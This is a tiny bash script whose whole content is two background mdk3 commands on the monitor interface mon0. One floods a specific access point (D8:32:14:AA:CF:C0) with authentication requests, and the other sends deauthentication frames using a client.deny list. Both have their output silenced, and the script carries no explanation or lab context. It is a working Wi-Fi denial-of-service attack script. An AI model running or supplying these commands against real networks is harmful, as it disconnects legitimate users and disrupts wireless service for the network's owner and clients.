#!/usr/bin/env bash

sudo mdk3 mon0 a -a D8:32:14:AA:CF:C0 -c -m >/dev/null 2>&1 &
sudo mdk3 mon0 d -b client.deny >/dev/null 2>&1 &
